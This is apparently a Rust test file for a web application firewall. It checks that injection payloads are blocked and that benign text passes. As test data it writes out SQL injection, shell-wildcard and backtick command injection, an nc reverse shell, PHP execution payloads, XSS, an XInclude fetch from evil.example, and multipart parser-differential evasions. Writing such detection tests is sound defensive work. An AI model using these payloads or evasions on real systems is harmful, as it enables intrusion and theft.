    let mut parts: Vec<(&str, &[u8])> = heads
        .iter()
        .map(|h| (h.as_str(), image.as_slice()))
        .collect();
    parts.push((
        "Content-Disposition: form-data; name=\"q\"",
        SQLI.as_bytes(),
    ));
    let (ct, body) = multipart_raw(&parts);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "after 300 photos"
    );
}

/// Part names and file names come from the part's header block, which is read up to
/// 8 KiB, and they count against the field budget: a body of huge names used to cost
/// seconds of CPU (86 parts with 60 KB names: 5.4 s) and a 10 MiB name ~122 MiB.
#[test]
fn part_names_are_bounded() {
    let w = Inspector::new();
    // a header block of megabytes is cut and flagged; the next part is still inspected
    let mut body = b"--b\r\nContent-Disposition: form-data; name=\"".to_vec();
    body.extend(std::iter::repeat_n(0xFFu8, 2 << 20));
    body.extend_from_slice(
        b"\"\r\n\r\nx\r\n--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n",
    );
    body.extend_from_slice(SQLI.as_bytes());
    body.extend_from_slice(b"\r\n--b--\r\n");
    let headers: Vec<(String, String)> = Vec::new();
    let r = w.inspect(&HttpRequest {
        path_and_query: "/upload",
        headers: &headers,
        content_type: Some("multipart/form-data; boundary=b"),
        body: &body,
    });
    assert!(
        r.findings
            .iter()
            .any(|f| f.indicators == ["inspection_limit"]),
        "{:?}",
        r.findings
    );
    assert!(
        r.findings
            .iter()
            .any(|f| f.location == "body:q" && f.score >= BLOCK)
    );
    // long names fill the field budget: flagged, and the rest isn't parsed
    let name = "n".repeat(8000);
    let heads: Vec<String> = (0..20)
        .map(|i| {
            format!("Content-Disposition: form-data; name=\"{name}{i}\"; filename=\"{name}.txt\"")
        })
        .collect();
    let parts: Vec<(&str, &[u8])> = heads.iter().map(|h| (h.as_str(), &b"x"[..])).collect();
    let (ct, body) = multipart_raw(&parts);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "names past the budget"
    );
    // ordinary names are fine
    let (ct, body) = multipart_raw(&[(
        "Content-Disposition: form-data; name=\"résumé\"; filename=\"John O'Brien - CV (final).pdf\"",
        &b"%PDF-1.7\n\x00\x01\x02"[..],
    )]);
    assert!(request_score(&w, &[], Some(&ct), &body) < BLOCK, "a CV");
}

/// RFC 2046: a delimiter is `--boundary` at the start of a line, followed by `--` or by
/// transport padding and a line break. The WAF used to take `--boundary` anywhere, so it
/// disagreed with the application's parser (Go, PHP, Werkzeug, busboy) about where parts
/// begin and end, and each of these scored 0.
#[test]
fn multipart_delimiters_are_matched_as_parsers_match_them() {
    let w = Inspector::new();
    let ct = Some("multipart/form-data; boundary=B");
    let part = |name: &str, value: &str| {
        format!("--B\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n")
    };
    // `--B--` in the middle of a value: parsers keep going and see the next part
    let body = format!("{}{}--B--\r\n", part("a", "x--B--"), part("q", SQLI));
    assert!(
        request_score(&w, &[], ct, body.as_bytes()) >= BLOCK,
        "mid-line close"
    );
    // `--Bx` is no delimiter: the payload is in the value, not in a header block
    let body = format!(
        "{}--B--\r\n",
        part("q", &format!("hello\r\n--Bx\r\nx: {SQLI}"))
    );
    assert!(request_score(&w, &[], ct, body.as_bytes()) >= BLOCK, "--Bx");
    // PHP parses a part after the closing delimiter
    let body = format!("{}--B--\r\n{}--B--\r\n", part("a", "x"), part("q", SQLI));
    assert!(
        request_score(&w, &[], ct, body.as_bytes()) >= BLOCK,
        "after close"
    );
    // a bare `\n--B` in a CRLF body: Go reads it as content, PHP as a part, so a payload
    // in its "header block" reaches Go uninspected, and a field hidden in a file part
    // reaches PHP; it is flagged
    let body = format!(
        "--B\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nx\n--B\r\nX: {SQLI}\r\n\r\ny\r\n--B--\r\n"
    );
    assert!(
        request_score(&w, &[], ct, body.as_bytes()) >= BLOCK,
        "bare LF delimiter"
    );
    let file = b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.bin\"\r\nContent-Type: application/octet-stream\r\n\r\n\x00\x01\x02\n--B\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nhidden\r\n--B--\r\n";
    assert!(
        request_score(&w, &[], ct, file) >= BLOCK,
        "a field hidden in a file"
    );
    // LF lines throughout are fine
    let lf = "--B\nContent-Disposition: form-data; name=\"a\"\n\nO'Brien\n--B\nContent-Disposition: form-data; name=\"b\"\n\nprose and more prose\n--B--\n";
    assert!(request_score(&w, &[], ct, lf.as_bytes()) < BLOCK, "LF body");
    // benign: dashes, signatures and the boundary inside lines
    let body = format!(
        "{}{}{}--B--\r\n",
        part(
            "comment",
            "Thanks O'Brien!\r\n-- \r\nBob\r\n----------\r\nsee --B in the docs"
        ),
        part("code", "x--; // decrement, then --B-- is just text"),
        part(
            "md",
            "Title\r\n-----\r\n- item\r\n--B is not at the start here: a--B"
        )
    );
    assert!(
        request_score(&w, &[], ct, body.as_bytes()) < BLOCK,
        "benign"
    );
}

/// Red-team harness (tools/redteam), pow-solver scenario: a JSON body sent as
/// `text/plain` was inspected as one value, so a payload that blocks as a JSON field got
/// through. The declared type is the client's choice: a body is read by its shape too.
#[test]
fn json_and_form_bodies_under_another_content_type() {
    let w = Inspector::new();
    let json = br#"{"id": "1 OR 1<=>1", "n": 5}"#;
    let form = b"id=1%20OR%201%3C%3D%3E1&n=5";
    for ct in [
        None,
        Some("text/plain"),
        Some("text/plain; charset=utf-8"),
        Some("application/octet-stream"),
        Some("application/x-www-form-urlencoded"),
        Some("text/html"),
        Some("application/xml"),
    ] {
        assert!(request_score(&w, &[], ct, json) >= BLOCK, "JSON as {ct:?}");
        assert!(
            request_score(&w, &[], ct, br#"[{"q": "<script>alert(1)</script>"}]"#) >= BLOCK,
            "JSON array as {ct:?}"
        );
    }
    for ct in [
        None,
        Some("text/plain"),
        Some("application/json"),
        Some("application/octet-stream"),
        Some("application/xml"),
    ] {
        assert!(request_score(&w, &[], ct, form) >= BLOCK, "form as {ct:?}");
    }
    assert!(request_score(&w, &[], Some("application/json"), br#""1 OR 1<=>1""#) >= BLOCK);

    for (ct, body) in [
        (
            "text/plain",
            &b"Hello, my name is O'Brien. Is this the right place? Thanks!"[..],
        ),
        (
            "text/plain",
            b"a=b is how most languages assign a value, isn't it? See https://example.com/doc?x=1&y=2",
        ),
        (
            "text/plain",
            br#"{"comment": "O'Brien asked: is 1 < 2? Yes, and 3 or 4 people agreed."}"#,
        ),
        ("text/plain", b"name=O'Brien&city=Cork&note=select a seat"),
        ("application/json", b"name=John&age=30"),
        ("text/plain", b"{not json, just braces} and a question?"),
        ("text/csv", b"name,city\nO'Brien,Cork\nSmith-Jones,Leeds\n"),
    ] {
        assert!(
            request_score(&w, &[], Some(ct), body) < BLOCK,
            "{ct}: {body:?}"
        );
    }
}

/// Red-team harness, rotating scenario: shell wildcards in place of the letters of a
/// command (`/u?r/b?n/i?` runs `/usr/bin/id`) or a file (`/e*c/pa*wd`). Only in command
/// position; question marks in prose and URLs, and globs that list files, stay clean.
#[test]
fn shell_wildcard_evasions() {
    let w = Inspector::new();
    let form = |v: &str| {
        w.inspect_value("body:host", v, true)
            .map_or(0.0, |f| f.score)
    };
    for attack in [
        "127.0.0.1`/u?r/b?n/i?`",
        "127.0.0.1%60%2Fu%3Fr%2Fb%3Fn%2Fi%3F%60",
        "127.0.0.1;/???/??t /???/p??s??",
        "/bin/c?t /e*c/pa*wd",
        "127.0.0.1|/b?n/c?t /e?c/p?s?w?",
        "$(/u?r/b?n/wh?am?)",
        "127.0.0.1;/???/??t${IFS}/???/p??s??",
        "127.0.0.1\n/b[i]n/c[a-z]t /e[t]c/p[a]sswd",
    ] {
        assert!(form(attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "Who is O'Brien? Where does he live?",
        "is the binary in /usr/bin?",
        "https://example.com/search?q=shoes&page=2",
        "/search?q=a+b&sort=price",
        "/target/\n*.log\n/build/*\n!/build/keep\n/**/node_modules\n/**/b*\n/bin/*",
        "rm -f /tmp/*.log",
        "cp src/*.rs /backup/",
        "Use `?` to match one character: `file?.txt` matches file1.txt",
        "Glob patterns like /usr/*/bin or ~/.config/**/*.toml are expanded by the shell.",
        "The pattern /var/log/*.[0-9] matches rotated logs; /tmp/??? matches three-letter names.",
        "/home/*/public_html",
    ] {
        assert!(form(benign) < BLOCK, "{benign}");
    }
}

/// Red-team harness (tools/redteam, 2026-11-29): a column comparison after a number with
/// SQL comments for spaces (`1/**/OR/**/hidden=1` scored 2 where `1 OR hidden=1` scores 7),
/// and a command in backticks glued to the host it follows (`127.0.0.1`id``, 4, like
/// Markdown inline code).
#[test]
fn comment_spaced_column_breakout_and_glued_backticks() {
    let w = Inspector::new();
    for attack in [
        "1/**/OR/**/hidden=1",
        "1/**/or/**/role='admin'",
        "0/*x*/or/*y*/is_admin=true",
        "1 /*!50000OR*/ hidden=1",
        "127.0.0.1`id`",
        "127.0.0.1`whoami`",
        "example.com` uname `",
        "x=`id`",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "O'Brien",
        "Use `id` to print your user id, or `ls` to list files.",
        "In MySQL quote names with backticks: SELECT users.`id` FROM users",
        "1/2 or more cups /* serves four */",
        "see http://example.com/*/index or docs",
        "price 10 or less",
        "a /* comment */ in C code, or an rlike b",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 932235 / 932340 (development data): a command chained at the very start of a
/// value (`;ps`, scored 5) is made to be appended to a command line. And a Markdown table
/// row whose column is named like a command (`| id | name |`) is no pipeline into `id`
/// (it was blocked); a row of real commands with arguments still scores high.
#[test]
fn a_value_that_starts_by_chaining_a_command() {
    let w = Inspector::new();
    for attack in [
        ";ps",
        ";perf --version",
        "&& id",
        "|| whoami",
        "; uname -a",
        "127.0.0.1 | id",
        "| id",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "| id | name | price |",
        ";) see you",
        "; this is a comment",
        "&& is a logical and",
        "O'Brien; ps: call me",
        "x;y",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 932180 / 933110 / 944140 (development data): a server script or restricted file
/// named in an upload header (`X-Filename: a.php`), as in a multipart file name; and the
/// names that are none (`safe.phpinfo`, `abc.botox.jpg`). Also a Java class in a cookie's
/// name (944), and a command chained at a value's start only with a shell's arguments.
#[test]
fn upload_headers_cookie_names_and_leading_commands() {
    let w = Inspector::new();
    for (k, v) in [
        ("X-Filename", "a.php"),
        ("X-File-Name", "shell.jsp"),
        ("X.Filename", "a.php5"),
        ("X_Filename", ".htaccess"),
        ("Cookie", "java.lang.Runtime=test"),
    ] {
        assert!(request_score(&w, &[(k, v)], None, b"") >= BLOCK, "{k}: {v}");
    }
    for (k, v) in [
        ("X-Filename", "abc.botox.jpg"),
        ("X-Filename", "holiday photo.jpeg"),
        ("X-File-Name", "safe.phpinfo"),
        ("Cookie", "_ga=GA1.2.3; PHPSESSID=abc123; wp-settings-1=x"),
    ] {
        assert!(request_score(&w, &[(k, v)], None, b"") < BLOCK, "{k}: {v}");
    }
    for benign in [
        ";top Something else, “The Title”",
        ";stat space",
        "; see below",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 932230 / 932250 (development data): a dangerous command run through another one
/// (`time sh -c whoami`, `watch -n 1 sh -i`), scored 6; prose with the same words is not.
#[test]
fn wrapped_commands() {
    let w = Inspector::new();
    for attack in [
        "time sh -c whoami",
        "watch -n 1 sh -i",
        "nohup bash -i",
        "timeout 5s nc -e /bin/sh 10.0.0.1 4444",
        "sudo -u root bash -c id",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "time is money",
        "nice python tutorials for beginners",
        "watch the sh show",
        "Please time how long it takes",
        "sudo make me a sandwich",
        "exec summary for the board",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 933100 / 933160 (development data): PHP's short echo tag with an expression
/// (`<?= "test"`, scored 5), and a high-risk call with a comment before its parenthesis
/// (`exec/*comment*/()`).
#[test]
fn php_short_echo_and_commented_calls() {
    let w = Inspector::new();
    for attack in [
        "<?= \"test\"",
        "<?=1;echo 1;",
        "<?= system('id') ?>",
        "exec/*comment*/('id')",
        "exec /*comment*/ ('ls')",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "<?xml version=\"1.0\"?>",
        "Is a <?= tag allowed in templates?",
        "exec summary (draft)",
        "the system (as designed) works",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 933100 (development data): Smarty's `{php}` block runs as PHP whatever follows it.
/// A brace around another word, or `php` in prose, is nothing.
#[test]
fn smarty_php_blocks() {
    let w = Inspector::new();
    for attack in [
        "{php}test{/php}",
        "{php}echo \"test\"",
        "{PHP}echo \"test\"",
        "{php}echo `id`;{/php}",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "{name} uses php {version}",
        "{\"php\": \"8.3\", \"node\": 22}",
        "tags: {php, laravel, mysql}",
        "{{ php_version }}",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 933150 (development data): a high-risk PHP function from the CRS list called with
/// PHP's argument syntax (scored 5); the same names in prose or with plain identifiers not.
#[test]
fn php_function_names_called_with_arguments() {
    let w = Inspector::new();
    for attack in [
        "posix_getpwuid('foo', 25)",
        "get_defined_functions()[0]",
        "base64_decode('aWQ=')",
        "file_get_contents($_GET['x'])",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "use base64_decode() to read the payload",
        "array_map(fn, xs) returns a new array",
        "call array_push() twice",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// CRS 941220 / 941130 (development data): a script URI as a link target without a call's
/// parentheses (`<a href="vbscript:MsgBox 1">`, scored 3), and an XInclude element that
/// fetches a document (scored 5).
#[test]
fn script_uri_attributes_and_xinclude() {
    let w = Inspector::new();
    for attack in [
        "<a href=\"vbscript:MsgBox 1\">XSS</a>",
        "<form action='javascript:alert`1`'>",
        "<acp xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"http://evil.example/x\"/></acp>",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "Never put javascript: in an href",
        "<a href=\"https://example.com/javascript-guide\">guide</a>",
        "XInclude (xi:include) merges XML documents",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// Paranoia level 2: the strict indicators count only there (CRS PL1 patterns real users
/// also send). Level 1, the default, leaves the same values below the block score.
#[test]
fn strict_indicators_need_paranoia_2() {
    use pattern_guard_waf::InspectLimits;
    let w = Inspector::new();
    let at = |level: u8, v: &str| {
        let req = HttpRequest {
            path_and_query: &format!("/p?x={}", v.replace(' ', "%20")),
            headers: &[],
            content_type: None,
            body: b"",
        };
        w.inspect_with(&req, InspectLimits::default().with_paranoia(level))
            .max_score()
    };
    for v in [
        "$a(1)",
        "$__['o'](5)",
        "[php]phpinfo();[/php]",
        "${cmd}",
        // a brace list (`{l,-lh}s`, which builds `ls -lhs`, blocks at level 1 as an
        // obfuscated command)
        "{id,name}",
        "x onabcdefgh=1",
        "window.location",
        "COALESCE(",
        "while(true);",
        "module.exports=",
        "cat<<<ifconfig",
        "opcache.jit=1255",
        "gunzip -c /var/log/sensitive_log_file.gz",
    ] {
        assert!(at(1, v) < BLOCK, "level 1: {v}");
        assert!(at(2, v) >= BLOCK, "level 2: {v}");
    }
    // prose stays below the block score at level 2 too
    for v in [
        "O'Brien",
        "time is money",
        "jQuery's $( selects elements",
        "while we wait",
    ] {
        assert!(at(2, v) < BLOCK, "level 2: {v}");
    }
}
